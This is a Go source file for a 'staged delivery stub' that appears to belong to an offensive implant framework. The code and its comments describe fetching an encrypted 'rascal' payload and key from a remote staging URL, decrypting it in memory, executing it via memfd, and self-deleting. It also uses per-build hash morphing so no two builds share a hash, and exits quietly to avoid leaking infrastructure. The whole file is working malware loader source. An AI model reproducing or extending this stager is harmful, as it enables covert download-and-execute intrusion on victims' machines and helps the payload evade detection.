// Command stub is the Mode-2 "staged" delivery stub described in
// docs/archive/STAGED_PAYLOAD_BLUEPRINT_V5.md (TEIL 1). It is the minimal on-target
// artifact: it fetches an encrypted rascal payload + a one-time key from a
// staging channel, decrypts in memory, deletes the one-time key, executes the
// rascal (memfd on Linux; temp-file exec elsewhere), and self-deletes.
//
// It deliberately links NONE of the mesh stack (no libp2p / GossipSub /
// BusyBOF / Armory) — only pkg/staging + pkg/transport. That keeps the stub
// smaller than the full rascal (measured ~12 MB vs ~33 MB with -s -w -trimpath).
// A Go binary cannot reach KB scale — the runtime plus the uTLS/http2/crypto
// stack has a hard floor in the low double-digit MB; the ~2-4 KB target applies
// only to the Mode-3 PIC C stub (stub-src/shellcode/), not this Go stub.
//
// Config is baked at build time via -ldflags "-X main.payloadURL=... -X ...".
// For local testing every field also falls back to an environment variable so
// the stub is exercisable without a custom build. SECRETS ARE NEVER ON ARGV:
// the PSK is either baked in or read from $MESH_PSK.
package main

import (
	"context"
	"net/http"
	"os"
	"time"

	"internal/sync-mesh/pkg/staging"

	// Linked for per-build hash morphing: kitgen's permutation pass injects junk
	// globals into pkg/buildtag and overrides buildtag.Stamp via -ldflags -X, so
	// every generated stub has a distinct hash (same mechanism as the rascal).
	_ "internal/sync-mesh/pkg/buildtag"
)

// Build-time-injected config (via -ldflags -X). Empty by default; each falls
// back to an environment variable so the stub can be tested without a build.
var (
	payloadURL string // -X main.payloadURL   ($RD_STAGE_PAYLOAD_URL)
	keyURL     string // -X main.keyURL        ($RD_STAGE_KEY_URL)
	psk        string // -X main.psk           ($MESH_PSK)  — secret
	argv0      string // -X main.argv0         ($RD_STAGE_ARGV0) — process name for the rascal
	fetchTO    string // -X main.fetchTO       ($RD_STAGE_TIMEOUT) — e.g. "90s"
)

func main() {
	cfg, ch, timeout, err := buildConfig()
	if err != nil {
		// Opsec-quiet: no channel config, no infra leaked. Exit non-zero so a
		// wrapping loader can tell the run did not proceed.
		os.Exit(2)
	}
	_ = ch // retained for symmetry; staging.Run reads it via cfg.Channel

	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()

	// On Linux/Unix a successful exec replaces this process and Run does not
	// return; on Windows the rascal is spawned and Run returns nil.
	if err := staging.Run(ctx, cfg); err != nil {
		os.Exit(1)
	}
}

// buildConfig assembles the staging.Config from baked-in vars with env
// fallbacks. Factored out of main so it is unit-testable without a build.
func buildConfig() (staging.Config, *staging.HTTPSChannel, time.Duration, error) {
	pURL := orEnv(payloadURL, "RD_STAGE_PAYLOAD_URL")
	kURL := orEnv(keyURL, "RD_STAGE_KEY_URL")
	key := orEnv(psk, "MESH_PSK")
	name := orEnv(argv0, "RD_STAGE_ARGV0")

	timeout := 90 * time.Second
	if s := orEnv(fetchTO, "RD_STAGE_TIMEOUT"); s != "" {
		if d, err := time.ParseDuration(s); err == nil && d > 0 {
			timeout = d
		}
	}

	if pURL == "" || kURL == "" || key == "" {
		return staging.Config{}, nil, 0, staging.ErrNoChannel
	}

	// The uTLS client derives its TLS SNI from the payload URL host
	// (channel_https.go); domain-fronting (SNI != Host) is not a goal here.
	ch := &staging.HTTPSChannel{
		PayloadURL: pURL,
		KeyURL:     kURL,
		Header:     stubAuthHeader(),
	}

	cfg := staging.Config{
		PSK:     key,
		Channel: ch,
	}
	if name != "" {
		cfg.RascalArgv = []string{name}
	}
	return cfg, ch, timeout, nil
}

// stubAuthHeader builds an optional Authorization header from $LOTS_TOKEN so the
// stub can pull from a token-gated staging endpoint. Baked deployments that need
// this typically embed the token via a wrapper; the token is never on argv.
func stubAuthHeader() http.Header {
	tok := os.Getenv("LOTS_TOKEN")
	if tok == "" {
		return nil
	}
	h := http.Header{}
	h.Set("Authorization", "Bearer "+tok)
	return h
}

// orEnv returns baked if non-empty, else the named environment variable.
func orEnv(baked, env string) string {
	if baked != "" {
		return baked
	}
	return os.Getenv(env)
}
